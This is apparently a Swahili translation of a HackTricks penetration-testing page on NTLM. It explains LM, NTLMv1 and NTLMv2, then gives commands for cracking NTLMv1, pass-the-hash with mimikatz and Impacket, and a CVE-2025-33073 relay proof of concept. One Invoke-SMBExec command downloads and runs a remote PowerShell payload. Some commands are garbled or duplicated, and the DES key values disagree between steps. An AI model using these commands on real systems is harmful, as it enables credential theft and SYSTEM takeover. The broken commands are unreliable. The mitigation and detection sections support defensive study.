# NTLM

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Taarifa za Msingi

Katika mazingira ambamo **Windows XP na Server 2003** zinatumika, heshi za LM (Lan Manager) hutumiwa, ingawa inajulikana sana kwamba zinaweza kuvunjwa kwa urahisi. Heshi fulani ya LM, `AAD3B435B51404EEAAD3B435B51404EE`, huashiria hali ambapo LM haitumiki; hii ndiyo heshi ya mfuatano tupu.

Kwa chaguomsingi, itifaki ya uthibitishaji ya **Kerberos** ndiyo njia kuu inayotumiwa. NTLM (NT LAN Manager) hutumika katika hali maalum: Active Directory haipo, kikoa hakipo, Kerberos haifanyi kazi kwa sababu ya usanidi usio sahihi, au miunganisho inapojaribiwa kwa kutumia anwani ya IP badala ya jina halali la seva pangishi.

Kuwepo kwa kichwa cha **"NTLMSSP"** kwenye pakiti za mtandao huashiria mchakato wa uthibitishaji wa NTLM.

Usaidizi wa itifaki za uthibitishaji za LM, NTLMv1 na NTLMv2 hutolewa na DLL maalum iliyo katika `%windir%\Windows\System32\msv1\_0.dll`.

**Mambo Muhimu**:

- Heshi za LM zinaweza kuvunjwa kwa urahisi, na heshi tupu ya LM (`AAD3B435B51404EEAAD3B435B51404EE`) huashiria kuwa haitumiki.
- Kerberos ndiyo njia chaguomsingi ya uthibitishaji; NTLM hutumika tu katika hali fulani.
- Pakiti za uthibitishaji za NTLM hutambulika kwa kichwa cha "NTLMSSP".
- Itifaki za LM, NTLMv1 na NTLMv2 zinaungwa mkono na faili ya mfumo `msv1\_0.dll`.

## <span class="translation-source-anchor" id="lm-ntlmv1-and-ntlmv2"></span>LM, NTLMv1 na NTLMv2

Unaweza kuangalia na kusanidi itifaki itakayotumika:

### <span class="translation-source-anchor" id="gui"></span>Kiolesura cha picha

Endesha _secpol.msc_ -> Sera za ndani -> Chaguo za usalama -> Usalama wa mtandao: kiwango cha uthibitishaji cha LAN Manager. Kuna viwango 6 (kuanzia 0 hadi 5).

![LM, NTLMv1 na NTLMv2 - Kiolesura cha picha: Endesha secpol.msc - Sera za ndani - Chaguo za usalama - Usalama wa mtandao: kiwango cha uthibitishaji cha LAN Manager. Kuna viwango 6 (kuanzia 0 hadi 5)](<../../images/image (919).png>)

### <span class="translation-source-anchor" id="registry"></span>Sajili

Hii itaweka kiwango cha 5:

```
reg add HKLM\SYSTEM\CurrentControlSet\Control\Lsa\ /v lmcompatibilitylevel /t REG_DWORD /d 5 /f
```

Thamani zinazowezekana:

```
0 - Send LM & NTLM responses
1 - Send LM & NTLM responses, use NTLMv2 session security if negotiated
2 - Send NTLM response only
3 - Send NTLMv2 response only
4 - Send NTLMv2 response only, refuse LM
5 - Send NTLMv2 response only, refuse LM & NTLM
```

## <span class="translation-source-anchor" id="basic-ntlm-domain-authentication-scheme"></span>Mpango wa msingi wa uthibitishaji wa kikoa wa NTLM

1. **Mtumiaji** anaingiza **vitambulisho vyake vya kuingia**
2. Mashine ya mteja **hutuma ombi la uthibitishaji** , likituma **jina la kikoa** na **jina la mtumiaji**
3. **Seva** hutuma **changamoto**
4. **Mteja husimba kwa njia fiche** **changamoto** kwa kutumia heshi ya nenosiri kama ufunguo na kuituma kama jibu
5. **Seva hutuma** kwa **kidhibiti cha kikoa** **jina la kikoa, jina la mtumiaji, changamoto na jibu**. Ikiwa **hakuna** Active Directory iliyosanidiwa au jina la kikoa ni jina la seva, vitambulisho **hukaguliwa ndani ya kompyuta**.
6. **Kidhibiti cha kikoa hukagua ikiwa kila kitu kiko sawa** na kutuma maelezo kwa seva

**Seva** na **Kidhibiti cha Kikoa** vinaweza kuunda **Chaneli Salama** kupitia seva ya **Netlogon** , kwa kuwa Kidhibiti cha Kikoa kinajua nenosiri la seva (limo ndani ya hifadhidata ya **NTDS.DIT** ).

### <span class="translation-source-anchor" id="local-ntlm-authentication-scheme"></span>Mpangilio wa uthibitishaji wa NTLM wa ndani

Uthibitishaji ni kama ule uliotajwa **awali, lakini** **seva** inajua **heshi ya mtumiaji** anayejaribu kuthibitisha utambulisho wake ndani ya faili ya **SAM** . Kwa hiyo, badala ya kuuliza Kidhibiti cha Kikoa, **seva itajikagua yenyewe** ikiwa mtumiaji anaweza kuthibitisha utambulisho wake.

### <span class="translation-source-anchor" id="ntlmv1-challenge"></span>Changamoto ya NTLMv1

**Urefu wa changamoto ni baiti 8** na **jibu lina urefu wa baiti 24** .

**Heshi ya NT (baiti 16)** hugawanywa katika **sehemu 3 za baiti 7 kila moja** (7B + 7B + (2B+0x00\*5)): **sehemu ya mwisho hujazwa sufuri**. Kisha, **changamoto** **husimbwa kwa njia fiche kando** kwa kutumia kila sehemu, na baiti **zinazotokana** na usimbaji fiche **huunganishwa**. Jumla: 8B + 8B + 8B = baiti 24.

**Matatizo**:

- Ukosefu wa **nasibu**
- Sehemu hizo 3 zinaweza **kushambuliwa kando** ili kupata heshi ya NT
- **DES inaweza kuvunjwa**
- Ufunguo wa 3º huundwa kila mara na **sufuri 5**.
- Kwa **changamoto ileile** **jibu** litakuwa **lilelile**. Kwa hiyo, unaweza kumpa mwathiriwa mfuatano "**1122334455667788**" kama **changamoto** , kisha kushambulia jibu kwa kutumia **majedwali ya rainbow yaliyokokotolewa mapema**.

### <span class="translation-source-anchor" id="ntlmv1-attack"></span>Shambulio la NTLMv1

Uwakilishaji usio na vikwazo si wa kawaida sana katika mazingira ya kisasa, lakini huduma ya **Print Spooler** inayoweza kufikiwa bado inaweza kutumiwa vibaya ili kulazimisha uthibitishaji kwenye seva pangishi hiyo.

Unaweza kutumia vibaya baadhi ya vitambulisho/vikao ambavyo tayari unavyo kwenye AD ili **kuiomba printa ithibitishe utambulisho wake** dhidi ya **seva pangishi iliyo chini ya udhibiti wako**. Kisha, ukitumia `metasploit auxiliary/server/capture/smb` au `responder` unaweza **kuweka changamoto ya uthibitishaji kuwa 1122334455667788**, kunasa jaribio la uthibitishaji, na ikiwa lilifanywa kwa kutumia **NTLMv1** , utaweza **kuivunja**.\
Ikiwa unatumia `responder` unaweza kujaribu **kutumia alama `--lm`** ili kujaribu **kushusha kiwango** cha **uthibitishaji**.\
_Kumbuka kuwa kwa mbinu hii uthibitishaji lazima ufanywe kwa kutumia NTLMv1 (NTLMv2 haifai)._

Kumbuka kuwa printa itatumia akaunti ya kompyuta wakati wa uthibitishaji, na akaunti za kompyuta hutumia **manenosiri marefu na nasibu** ambayo **huenda usiweze kuyafumbua** kwa kutumia **kamusi** za kawaida. Lakini uthibitishaji wa **NTLMv1** **hutumia DES** ([maelezo zaidi hapa](#ntlmv1-challenge)), kwa hivyo ukitumia baadhi ya huduma zilizobobea katika kufumbua DES utaweza kuifumbua (kwa mfano, unaweza kutumia [https://crack.sh/](https://crack.sh) au [https://ntlmv1.com/](https://ntlmv1.com)).

### <span class="translation-source-anchor" id="ntlmv1-attack-with-hashcat"></span>Shambulio la NTLMv1 kwa kutumia hashcat

NTLMv1 pia inaweza kushambuliwa kwa kutumia [NTLMv1 Multi Tool](https://github.com/evilmog/ntlmv1-multi), ambayo hubadilisha ujumbe wa NTLMv1 uliokamatwa kuwa miundo inayofaa kwa Hashcat.<sup>[[1]](#references)</sup>

Amri

```bash
python3 ntlmv1.py --ntlmv1 hashcat::DUSTIN-5AA37877:76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595:1122334455667788
```

ingetoa matokeo yafuatayo:

```bash
['hashcat', '', 'DUSTIN-5AA37877', '76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D', '727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595', '1122334455667788']

Hostname: DUSTIN-5AA37877
Username: hashcat
Challenge: 1122334455667788
LM Response: 76365E2D142B5612980C67D057EB9EFEEE5EF6EB6FF6E04D
NT Response: 727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
CT1: 727B4E35F947129E
CT2: A52B9CDEDAE86934
CT3: BB23EF89F50FC595

To Calculate final 4 characters of NTLM hash use:
./ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

To crack with hashcat create a file with the following contents:
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788

To crack with hashcat:
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1

To Crack with crack.sh use the following token
NTHASH:727B4E35F947129EA52B9CDEDAE86934BB23EF89F50FC595
```

Unda faili yenye maudhui ya:

```bash
727B4E35F947129E:1122334455667788
A52B9CDEDAE86934:1122334455667788
```

Endesha hashcat (ni bora kuisambaza kupitia zana kama hashtopolis), kwa kuwa vinginevyo itachukua siku kadhaa.

```bash
./hashcat -m 14000 -a 3 -1 charsets/DES_full.charset --hex-charset hashes.txt ?1?1?1?1?1?1?1?1
```

Katika hali hii tunajua kuwa nenosiri ni password, kwa hivyo tutatumia njia ya mkato kwa madhumuni ya onyesho:

```bash
python ntlm-to-des.py --ntlm b4b9b02e6f09a9bd760f388b67351e2b
DESKEY1: b55d6d04e67926
DESKEY2: bcba83e6895b9d

echo b55d6d04e67926>>des.cand
echo bcba83e6895b9d>>des.cand
```

Sasa tunahitaji kutumia hashcat-utilities kubadilisha funguo za DES zilizofumbuliwa kuwa sehemu za heshi ya NTLM:

```bash
./hashcat-utils/src/deskey_to_ntlm.pl b55d6d05e7792753
b4b9b02e6f09a9 # this is part 1

./hashcat-utils/src/deskey_to_ntlm.pl bcba83e6895b9d
bd760f388b6700 # this is part 2
```

Hatimaye, sehemu ya mwisho:

```bash
./hashcat-utils/src/ct3_to_ntlm.bin BB23EF89F50FC595 1122334455667788

586c # this is the last part
```

Ziunganishe pamoja:

```bash
NTHASH=b4b9b02e6f09a9bd760f388b6700586c
```

### <span class="translation-source-anchor" id="ntlmv2-challenge"></span>Changamoto ya NTLMv2

**Urefu wa changamoto ni baiti 8** na **majibu 2 hutumwa**: Jibu moja lina urefu wa **baiti 24** na urefu wa **jingine** ni **wa kubadilika**.

**Jibu la kwanza** huundwa kwa kusimba kwa kutumia **HMAC_MD5** **mfuatano** unaoundwa na **mteja na kikoa** , na kwa kutumia **ufunguo** wa **heshi ya MD4** ya **heshi ya NT**. Kisha, **matokeo** yatatumika kama **ufunguo** wa kusimba **changamoto** kwa kutumia **HMAC_MD5** . Kisha, **changamoto ya mteja ya baiti 8 itaongezwa**. Jumla: B 24.

**Jibu la pili** huundwa kwa kutumia **thamani kadhaa** (changamoto mpya ya mteja, **muhuri wa muda** ili kuzuia **mashambulizi ya kurudia**...)

Ikiwa una **PCAP iliyo na mabadilishano ya uthibitishaji yaliyofaulu**, toa kikoa, jina la mtumiaji, changamoto ya seva na jibu la NTLMv2, panga data iliyokamatwa katika muundo wa Hashcat, kisha utumie modi `5600` kujaribu kurejesha nenosiri. Mwongozo wa vitendo uliohifadhiwa unaendelea kueleza utaratibu wa kutoa sehemu za pakiti, huku mifano ya Hashcat ikifafanua muundo unaokubalika kwa sasa.<sup>[[2]](#references)[[7]](#references)</sup>

## <span class="translation-source-anchor" id="pass-the-hash"></span>Kupitisha heshi

**Baada ya kupata heshi ya mwathiriwa**, unaweza kuitumia **kujifanya** kuwa yeye.\
Unahitaji kutumia **zana** itakayoweza **kutekeleza** **uthibitishaji wa NTLM kwa kutumia** **hashi** hiyo, **au** unaweza kuunda **sessionlogon** mpya na **kuingiza** **hashi** hiyo ndani ya **LSASS**, ili kila **uthibitishaji wa NTLM unapofanywa**, **heshi hiyo itumike.** Hilo ndilo chaguo linalotumiwa na mimikatz.

**Tafadhali kumbuka kuwa unaweza kufanya mashambulizi ya Pass-the-Hash pia kwa kutumia akaunti za kompyuta.**

### **Mimikatz**

**Lazima iendeshwe kama msimamizi**

```bash
Invoke-Mimikatz -Command '"sekurlsa::pth /user:username /domain:domain.tld /ntlm:NTLMhash /run:powershell.exe"'
```

Hii huzindua mchakato chini ya mtumiaji wa sasa wa ndani, huku LSASS ikihusisha kitambulisho kilichotolewa na kuingia kwa mtandao kwa mtumiaji huyo. Kisha unaweza kufikia rasilimali za mtandao kama mtumiaji aliyetolewa, sawa na `runas /netonly`, bila kujua nenosiri lisilosimbwa.

### <span class="translation-source-anchor" id="pass-the-hash-from-linux"></span>Pass-the-Hash kutoka Linux

Unaweza kupata uwezo wa kutekeleza msimbo kwenye mashine za Windows kwa kutumia Pass-the-Hash kutoka Linux.\
[**Angalia mifano ya vitendo ya utekelezaji wa Pass-the-Hash kwa kutumia Impacket PsExec.**](../lateral-movement/psexec-and-winexec.md#impacket-psexecpy-psexec-like)

### <span class="translation-source-anchor" id="impacket-windows-compiled-tools"></span>Zana za Impacket zilizokusanywa kwa Windows

Unaweza kupakua[ faili za Impacket za Windows hapa](https://github.com/ropnop/impacket_static_binaries/releases/tag/0.9.21-dev-binaries).

- **psexec_windows.exe** `C:\AD\MyTools\psexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.my.domain.local`
- **wmiexec.exe** `wmiexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local`
- **atexec.exe** (Katika hali hii unahitaji kubainisha amri; cmd.exe na powershell.exe hazifai kupata ganda shirikishi)`C:\AD\MyTools\atexec_windows.exe -hashes ":b38ff50264b74508085d82c69794a4d8" svcadmin@dcorp-mgmt.dollarcorp.moneycorp.local 'whoami'`
- Kuna faili nyingine nyingi zaidi za Impacket...

### Invoke-TheHash

Unaweza kupata hati za PowerShell hapa: [https://github.com/Kevin-Robertson/Invoke-TheHash](https://github.com/Kevin-Robertson/Invoke-TheHash)<sup>[[3]](#references)</sup>

#### Invoke-SMBExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-WMIExec

```bash
Invoke-SMBExec -Target dcorp-mgmt.my.domain.local -Domain my.domain.local -Username username -Hash b38ff50264b74508085d82c69794a4d8 -Command 'powershell -ep bypass -Command "iex(iwr http://172.16.100.114:8080/pc.ps1 -UseBasicParsing)"' -verbose
```

#### Invoke-SMBClient

```bash
Invoke-SMBClient -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 [-Action Recurse] -Source \\dcorp-mgmt.my.domain.local\C$\ -verbose
```

#### Invoke-SMBEnum

```bash
Invoke-SMBEnum -Domain dollarcorp.moneycorp.local -Username svcadmin -Hash b38ff50264b74508085d82c69794a4d8 -Target dcorp-mgmt.dollarcorp.moneycorp.local -verbose
```

#### Invoke-TheHash

Chaguo hili la kukokotoa linajumuisha modi zilizotajwa awali. Unaweza kubainisha **wapangishi kadhaa**, kuondoa lengwa maalum, na kuchagua _SMBExec, WMIExec, SMBClient,_ au _SMBEnum_. Ukichagua **SMBExec** au **WMIExec** bila kigezo cha _**Command**_ , hukagua tu ikiwa una ruhusa za kutosha.

```
Invoke-TheHash -Type WMIExec -Target 192.168.100.0/24 -TargetExclude 192.168.100.50 -Username Administ -ty    h F6F38B793DB6A94BA04A52F1D3EE92F0
```

### <span class="translation-source-anchor" id="evil-winrm-pass-the-hash"></span>[Evil-WinRM: Kutumia Hash](../../network-services-pentesting/5985-5986-pentesting-winrm.md#using-evil-winrm)

### <span class="translation-source-anchor" id="windows-credentials-editor-wce"></span>Kihariri cha Vitambulisho vya Windows (WCE)

**Lazima iendeshwe kama msimamizi**

Zana hii hufanya jambo lilelile kama mimikatz (hubadilisha kumbukumbu ya LSASS).

```
wce.exe -s <username>:<domain>:<hash_lm>:<hash_nt>
```

### <span class="translation-source-anchor" id="manual-windows-remote-execution-with-username-and-password"></span>Utekelezaji wa mbali wa Windows kwa mkono ukitumia jina la mtumiaji na nenosiri


{{#ref}}
../lateral-movement/
{{#endref}}

## <span class="translation-source-anchor" id="extracting-credentials-from-a-windows-host"></span>Kutoa vitambulisho kutoka kwa mashine ya Windows

Kwa maelezo zaidi, angalia [**Kuiba Vitambulisho vya Windows**](../stealing-credentials/README.md).

## <span class="translation-source-anchor" id="internal-monologue-attack"></span>Shambulio la Monologue ya Ndani

Shambulio la Monologue ya Ndani ni mbinu fiche ya kutoa vitambulisho inayomwezesha mshambuliaji kupata heshi za NTLM kutoka kwenye mashine ya mwathiriwa **bila kuingiliana moja kwa moja na mchakato wa LSASS**. Tofauti na Mimikatz, ambayo husoma heshi moja kwa moja kutoka kwenye kumbukumbu na mara nyingi huzuiwa na suluhisho za usalama wa vituo vya mwisho au Credential Guard, shambulio hili hutumia **miito ya ndani kwa kifurushi cha uthibitishaji cha NTLM (MSV1_0) kupitia Kiolesura cha Mtoa Huduma wa Usaidizi wa Usalama (SSPI)**. Kwanza, mshambuliaji **hupunguza kiwango cha mipangilio ya NTLM** (kwa mfano, LMCompatibilityLevel, NTLMMinClientSec, RestrictSendingNTLMTraffic) ili kuhakikisha kuwa NetNTLMv1 inaruhusiwa. Kisha hujifanya kuwa tokeni za watumiaji zilizopo zilizopatikana kutoka kwa michakato inayoendeshwa na kuanzisha uthibitishaji wa NTLM ndani ya mashine ili kuzalisha majibu ya NetNTLMv1 kwa kutumia changamoto inayojulikana.<sup>[[4]](#references)</sup>

Baada ya kunasa majibu haya ya NetNTLMv1, mshambuliaji anaweza kurejesha haraka heshi za awali za NTLM kwa kutumia **majedi ya rainbow yaliyokokotolewa mapema**, na hivyo kuwezesha mashambulizi zaidi ya Pass-the-Hash kwa ajili ya kusonga upande hadi upande. Muhimu zaidi, Shambulio la Monologue ya Ndani hubaki fiche kwa sababu halizalishi trafiki ya mtandao, haliingizi msimbo wala kuanzisha utupaji wa moja kwa moja wa kumbukumbu, jambo linalofanya iwe vigumu zaidi kwa watetezi kuligundua ikilinganishwa na mbinu za kawaida kama Mimikatz.

Ikiwa NetNTLMv1 haikubaliki—kwa sababu ya sera za usalama zilizowekwa—basi mshambuliaji anaweza kushindwa kupata jibu la NetNTLMv1.

Ili kushughulikia hali hii, zana ya Internal Monologue ilisasishwa: Hupata tokeni ya seva kwa nguvu kwa kutumia `AcceptSecurityContext()` ili bado iweze **kunasa majibu ya NetNTLMv2** iwapo NetNTLMv1 itashindwa. Ingawa NetNTLMv2 ni ngumu zaidi kuvunja, bado hufungua njia ya mashambulizi ya relay au mashambulizi ya kubahatisha yasiyo mtandaoni katika hali chache.

PoC inapatikana katika **[https://github.com/eladshamir/Internal-Monologue](https://github.com/eladshamir/Internal-Monologue)**.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="ntlm-relay-and-responder"></span>Relay ya NTLM na Responder

**Soma mwongozo wa kina zaidi kuhusu jinsi ya kutekeleza mashambulizi hayo hapa:**


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

## <span class="translation-source-anchor" id="parse-ntlm-challenges-from-a-network-capture"></span>Changanua changamoto za NTLM kutoka kwenye nakala ya trafiki ya mtandao

**Unaweza kutumia** [**https://github.com/mlgualtieri/NTLMRawUnHide**](https://github.com/mlgualtieri/NTLMRawUnHide)

## <span class="translation-source-anchor" id="ntlm--kerberos-reflection-via-serialized-spns-cve-2025-33073"></span>*Tafakari* ya NTLM na Kerberos kupitia SPN zilizofuatishwa (CVE-2025-33073)

Windows ina vihafifishaji kadhaa vinavyojaribu kuzuia mashambulizi ya *tafakari* ambapo uthibitishaji wa NTLM (au Kerberos) unaotoka kwenye seva pangishi hurudishwa kupitia relay kwenye seva pangishi **hiyo hiyo** ili kupata haki za SYSTEM.  

Microsoft ilivunja minyororo mingi ya mashambulizi iliyokuwa ikijulikana kwa umma kupitia MS08-068 (SMB→SMB), MS09-013 (HTTP→SMB), MS15-076 (DCOM→DCOM) na viraka vilivyofuata, hata hivyo **CVE-2025-33073** inaonyesha kuwa ulinzi bado unaweza kuepukwa kwa kutumia vibaya jinsi **kiteja cha SMB kinavyofupisha Service Principal Names (SPN)** zilizo na maelezo ya lengwa yaliyowekwa katika muundo wa mfululizo (*marshalled* ).<sup>[[5]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="tldr-of-the-bug"></span>Muhtasari wa hitilafu
1. Mshambulizi husajili **rekodi ya DNS A** ambayo lebo yake husimba SPN iliyowekwa katika muundo wa mfululizo – kwa mfano:
   `srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA → 10.10.10.50`
2. Mwathiriwa hulazimishwa kuthibitisha utambulisho kwenye jina hilo la seva pangishi (PetitPotam, DFSCoerce, n.k.).
3. Kiteja cha SMB kinapopitisha mfuatano wa lengwa `cifs/srv11UWhRCAAAAA…` kwa `lsasrv!LsapCheckMarshalledTargetInfo`, mwito wa `CredUnmarshalTargetInfo` **huondoa** blobu iliyosimbwa kwa mfululizo, na kubakiza **`cifs/srv1`**.
4. `msv1_0!SspIsTargetLocalhost` (au inayolingana nayo ya Kerberos) sasa huchukulia lengwa kuwa *localhost* kwa sababu sehemu fupi ya jina la seva pangishi inalingana na jina la kompyuta (`SRV1`).
5. Kwa hiyo, seva huweka `NTLMSSP_NEGOTIATE_LOCAL_CALL` na kuingiza **tokeni ya ufikiaji ya SYSTEM ya LSASS** katika muktadha (kwa Kerberos, ufunguo mdogo wa kipindi wenye alama ya SYSTEM huundwa).
6. Kuelekeza upya uthibitishaji huo kwa `ntlmrelayx.py` **au** `krbrelayx.py` hutoa haki kamili za SYSTEM kwenye seva pangishi hiyo hiyo.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="quick-poc"></span>Mfano wa haraka wa PoC
```bash
# Add malicious DNS record
dnstool.py -u 'DOMAIN\\user' -p 'pass' 10.10.10.1 \
          -a add -r srv11UWhRCAAAAAAAAAAAAAAAAAAAAAAAAAAAAwbEAYBAAAA \
          -d 10.10.10.50

# Trigger authentication
PetitPotam.py -u user -p pass -d DOMAIN \
             srv11UWhRCAAAAAAAAAAAAAAAAA… TARGET.DOMAIN.LOCAL

# Relay listener (NTLM)
ntlmrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support

# Relay listener (Kerberos) – remove NTLM mechType first
krbrelayx.py -t TARGET.DOMAIN.LOCAL -smb2support
```

### <span class="translation-source-anchor" id="patch--mitigations"></span>Kiraka na hatua za kupunguza hatari
* Kiraka cha KB cha **CVE-2025-33073** huongeza ukaguzi katika `mrxsmb.sys::SmbCeCreateSrvCall` unaozuia muunganisho wowote wa SMB ambao lengwa lake lina maelezo yaliyowekwa katika muundo wa mfululizo (`CredUnmarshalTargetInfo` ≠ `STATUS_INVALID_PARAMETER`).<sup>[[5]](#references)[[6]](#references)</sup>
* Lazimisha **utiaji sahihi wa SMB** kwenye maeneo lengwa ya uelekezaji upya wa SMB. Kwa maeneo mengine lengwa, tathmini mahitaji ya utiaji sahihi au Extended Protection ya itifaki husika na kiwango cha viraka; utiaji sahihi wa SMB pekee hauamui kama uelekezaji upya wa WinRM kupitia HTTPS unawezekana.
* Fuatilia rekodi za DNS zinazofanana na `*<base64>...*` na uzuie njia za kulazimisha uthibitishaji (PetitPotam, DFSCoerce, AuthIP...).

### <span class="translation-source-anchor" id="detection-ideas"></span>Mawazo ya ugunduzi
* Kunasa trafiki ya mtandao yenye `NTLMSSP_NEGOTIATE_LOCAL_CALL` ambapo IP ya kiteja ≠ IP ya seva.
* Kerberos AP-REQ yenye ufunguo mdogo wa kipindi na jina kuu la mteja linalolingana na jina la seva pangishi.
* Kuingia kwa SYSTEM katika matukio ya Windows 4624/4648, kunakofuatwa mara moja na maandishi ya SMB ya mbali kutoka kwa seva pangishi hiyo hiyo.<sup>[[5]](#references)</sup>

Jina la DNS la maelezo lengwa yaliyosimbwa kwa mfululizo pia linaweza kuelekeza uthibitishaji uliolazimishwa kwa mshambulizi, kwa ajili ya **uelekezaji upya wa itifaki tofauti** hadi kwenye kituo cha uandikishaji wa wavuti cha AD CS. Haya ni matokeo tofauti na uakisi kwenye seva pangishi hiyo hiyo: [masharti ya uandikishaji ya ESC8](../active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8), haki za kuandika DNS, njia ya kulazimisha uthibitishaji na kiwango cha viraka vya lengwa lazima vitathminiwe kila kimoja kivyake.

Kwa toleo la **Machi 2026** la uakisi wa ndani linalotumia vibaya **milango holela ya SMB** na **utumizi upya wa muunganisho wa TCP** ili kufikia `NT AUTHORITY\SYSTEM`, angalia:

{{#ref}}
../windows-local-privilege-escalation/local-ntlm-reflection-via-smb-arbitrary-port.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Marejeleo
- [1] [evilmog/ntlmv1-multi – zana nyingi za NTLMv1](https://github.com/evilmog/ntlmv1-multi)
- [2] [Hashi za mfano za Hashcat – NetNTLMv2 (hali ya 5600)](https://hashcat.net/wiki/doku.php?id=example_hashes)
- [3] [Kevin-Robertson/Invoke-TheHash – Zana za PowerShell za Pass The Hash](https://github.com/Kevin-Robertson/Invoke-TheHash)
- [4] [Shambulio la Internal Monologue: Kupata Hashi za NTLM bila Kugusa LSASS](https://github.com/eladshamir/Internal-Monologue)
- [5] [Uakisi wa NTLM Umekufa, Uishi kwa Muda Mrefu Uakisi wa NTLM!](https://www.synacktiv.com/en/publications/ntlm-reflection-is-dead-long-live-ntlm-reflection-an-in-depth-analysis-of-cve-2025)
- [6] [MSRC – CVE-2025-33073](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-33073)
- [7] [Kuvunja Hashi ya NTLMv2 – 801Labs (Kumbukumbu ya Mtandao)](https://web.archive.org/web/20211206031936/http://www.801labs.org/research-portal/post/cracking-an-ntlmv2-hash/)

{{#include ../../banners/hacktricks-training.md}}
